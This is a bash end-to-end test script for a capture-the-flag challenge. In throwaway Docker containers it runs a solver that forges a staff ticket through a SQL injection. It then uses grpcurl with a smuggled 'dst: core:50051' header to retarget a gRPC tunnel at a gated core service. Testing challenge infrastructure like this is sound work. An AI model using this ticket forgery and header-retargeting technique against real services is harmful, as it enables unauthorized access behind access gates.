#!/usr/bin/env bash
# l6 end-to-end: the full challenge chain against the real stack, all in
# docker on a throwaway "challenge" network (mirrors the event deployment).
#
#   l5 desk ── kid SQLi ── forged staff ticket      (solver/l5_forge.py)
#   l6 tunnel: grpcurl → connect → UDP/ARQ → proxy → dummy
#   the bug: grpcurl -H 'dst: core:50051' retargets the tunnel at the core
#   the gate: staff ticket required for the core
#
# The "player machine" is a container with grpcurl + the l6 client binary
# (the same binary the players are handed — one binary, both modes).
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
L6="$ROOT/services/l6"
NET=ctfcup-e2e
BIN="$L6/bin"
WORK="$BIN/e2e-work"
mkdir -p "$WORK"

die() { echo "[-] $*" >&2; exit 1; }
docker info >/dev/null 2>&1 || die "docker daemon down"

echo "[*] building (one binary, both modes — the player handout is this exact binary)"
DOCKER_ARCH="$(docker version --format '{{.Server.Arch}}')"
mkdir -p "$BIN"
(cd "$ROOT/services/l5" && CGO_ENABLED=0 GOOS=linux GOARCH="$DOCKER_ARCH" go build -o "$BIN/l5desk" ./cmd/l5)
(cd "$L6" && CGO_ENABLED=0 GOOS=linux GOARCH="$DOCKER_ARCH" go build -o "$BIN/l6" ./cmd/l6)
(cd "$L6" && CGO_ENABLED=0 GOOS=linux GOARCH="$DOCKER_ARCH" go build -o "$BIN/dummy" ./dummy)

echo "[*] player image (grpcurl)"
if ! docker image inspect ctfcup-e2e-player >/dev/null 2>&1; then
  docker build -q -t ctfcup-e2e-player - >"$WORK/build.log" 2>&1 <<'EOF' || { cat "$WORK/build.log"; die "player image build failed"; }
FROM golang:1.26-alpine
RUN go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest
ENV PATH=$PATH:/go/bin
EOF
fi

cleanup() {
  docker rm -f e2e-l5 e2e-l6 e2e-dummy e2e-core e2e-player >/dev/null 2>&1 || true
  docker network rm "$NET" >/dev/null 2>&1 || true
}
trap cleanup EXIT
docker network create "$NET" >/dev/null 2>&1 || true

echo "[*] starting the challenge network"
docker run -d --name e2e-l5    --network "$NET" --network-alias l5 \
  -v "$BIN:/ctf:ro" -e FLAG_L5=ctfcup{layer5} alpine /ctf/l5desk >/dev/null
docker run -d --name e2e-dummy --network "$NET" --network-alias dummy \
  -v "$BIN:/ctf:ro" -e DUMMY_NAME=dummy -e DUMMY_CORE=core:50051 \
  alpine /ctf/dummy >/dev/null
docker run -d --name e2e-core  --network "$NET" --network-alias core \
  -v "$BIN:/ctf:ro" -e DUMMY_NAME=core -e DUMMY_CORE=core:50051 \
  alpine /ctf/dummy >/dev/null
docker run -d --name e2e-l6    --network "$NET" --network-alias l6 \
  -v "$BIN:/ctf:ro" -e L6_BACKEND=dummy:50051 -e L6_DESK=l5:7777 \
  alpine /ctf/l6 proxy >/dev/null
sleep 1

echo "[*] l5: forging the staff ticket via the kid SQLi"
FORGE_OUT="$(docker run --rm --network "$NET" -v "$ROOT/solver:/solve:ro" \
  python:3-alpine python3 /solve/l5_forge.py l5 7777)"
echo "$FORGE_OUT" | sed 's/^/      /'
STAFF="$(echo "$FORGE_OUT" | sed -n 's/^\[+\] FORGED: //p')"
VISITOR="$(echo "$FORGE_OUT" | sed -n 's/^\[\*\] VISITOR: //p')"
[ -n "$STAFF" ]   || die "no staff ticket from forge.py"
[ -n "$VISITOR" ] || die "no visitor ticket from forge.py"
echo "$FORGE_OUT" | grep -q "flag: ctfcup{layer5}" || die "FLAG_L5 not captured"

echo "[*] l6: the player machine — connect client + grpcurl"
docker run -d --name e2e-player --network "$NET" -v "$BIN:/ctf:ro" \
  ctfcup-e2e-player sh -c "/ctf/l6 connect l6:7778 --listen 127.0.0.1:50051" >/dev/null
sleep 1

g() { docker exec e2e-player grpcurl -plaintext "$@"; }

echo "[*] no ticket → the gate answers"
if g 127.0.0.1:50051 list >/dev/null 2>"$WORK/err"; then
  die "call without a ticket should fail"
fi
grep -q "ticket required" "$WORK/err" || { cat "$WORK/err"; die "want 'ticket required'"; }

echo "[*] reflection through the tunnel (visitor ticket, default dst)"
LIST="$(g -H "x-ticket: $VISITOR" 127.0.0.1:50051 list)"
echo "$LIST" | sed 's/^/      /'
echo "$LIST" | grep -q "dummy.Echo" || die "reflection should list dummy.Echo"
echo "$LIST" | grep -q "dummy.Info" || die "reflection should list dummy.Info"

echo "[*] echo through the tunnel"
ECHO="$(g -H "x-ticket: $VISITOR" -d '{"text":"e2e"}' 127.0.0.1:50051 dummy.Echo/Echo)"
echo "      $ECHO"
echo "$ECHO" | grep -q "echo: e2e" || die "echo round-trip failed"

echo "[*] visitor ticket at the core → rejected by the gate"
if g -H "x-ticket: $VISITOR" -H "dst: core:50051" \
     -d '{}' 127.0.0.1:50051 dummy.Info/Info >/dev/null 2>"$WORK/err"; then
  die "visitor at the core should be rejected"
fi
grep -q "visitor tickets are not valid at the core" "$WORK/err" || { cat "$WORK/err"; die "want the pointed gate error"; }

echo "[*] THE EXPLOIT: staff ticket + dst pollution → the core"
INFO="$(g -H "x-ticket: $STAFF" -H "dst: core:50051" -d '{}' 127.0.0.1:50051 dummy.Info/Info)"
echo "      $INFO"
echo "$INFO" | grep -q '"backend": "core"' || die "the call should have landed on the core instance"

echo
echo "[+] e2e OK: l5 SQLi → staff ticket → tunnel → pollution → gate → core"
